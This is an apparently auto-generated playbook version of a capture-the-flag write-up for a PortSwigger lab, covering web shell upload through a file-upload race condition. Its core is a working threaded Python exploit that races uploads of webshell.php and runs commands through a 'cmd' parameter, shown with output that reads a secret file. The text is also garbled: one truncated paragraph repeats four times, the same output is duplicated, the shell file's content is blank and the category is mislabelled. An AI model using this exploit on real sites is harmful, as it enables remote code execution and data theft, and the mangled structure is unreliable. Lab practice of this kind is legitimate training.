# Web shell upload via race condition

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3131503B67A5504E`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via race condition! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via race condition! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Web shell upload via race condition and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

python, file

## Phases

### exploitation: Exploitation

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. In the lab hint, it provides the image upload function PHP code: Let's break it down: When we upload a file, it'll create a temporary file, which the uploaded one After that, it checks our file contains viruse or not, and check the file type Function checkFileType($fileName) checks the extension is jpg or png Armed with above information, we can see that it's vulnerable to race condition. This is

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7]
└─# python3 exploit.py -c id
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7]
└─# python3 exploit.py -c 'cat /home/carlos/secret'
fiLAg8UZ69fWjhobLxO4cy4q12RmCCbq

### exploitation: Exploitation (command 2)

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. In the lab hint, it provides the image upload function PHP code: Let's break it down: When we upload a file, it'll create a temporary file, which the uploaded one After that, it checks our file contains viruse or not, and check the file type Function checkFileType($fileName) checks the extension is jpg or png Armed with above information, we can see that it's vulnerable to race condition. This is

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7]
└─# echo "" > webshell.php

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7]
└─# python3 exploit.py -c id
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7]
└─# python3 exploit.py -c 'cat /home/carlos/secret'
fiLAg8UZ69fWjhobLxO4cy4q12RmCCbq

### exploitation: Exploitation (command 3)

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. In the lab hint, it provides the image upload function PHP code: Let's break it down: When we upload a file, it'll create a temporary file, which the uploaded one After that, it checks our file contains viruse or not, and check the file type Function checkFileType($fileName) checks the extension is jpg or png Armed with above information, we can see that it's vulnerable to race condition. This is

```py
#!/usr/bin/python3

import requests
from threading import Thread
from time import sleep
import argparse

def sendRequest(url, cookie, files, data):
    requests.post(url + 'my-account/avatar', cookies=cookie, files=files, data=data)

def receiveRequest(url, command):
    requestGET = requests.get(url + f'files/avatars/webshell.php?cmd={command}')

    if requestGET.status_code == 200 and requestGET.text != '':
        print(requestGET.text)

def main():
    url = 'https://0ad6002d040af2d7c0a5b8e200a9004e.web-security-academy.net/'

    cookie = {
        'session': 'YOUR_SESSIONID'
    }

    files = {
        'avatar': open('./webshell.php', 'rb')
    }

    data = {
        'user': 'wiener',
        'csrf': 'YOUR_CSRF_TOKEN'
    }

    # Create 200 jobs
    for job in range(200):
        Thread(target=sendRequest, args=(url, cookie, files, data)).start()
        Thread(target=receiveRequest, args=(url, args.command)).start()

if __name__ == '__main__':
    parser = argparse.ArgumentParser()
    parser.add_argument('-c', '--command', required=True, help='The command you want to execute.')
    args = parser.parse_args()

    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7]
└─# python3 exploit.py -c id
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7]
└─# python3 exploit.py -c 'cat /home/carlos/secret'
fiLAg8UZ69fWjhobLxO4cy4q12RmCCbq

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
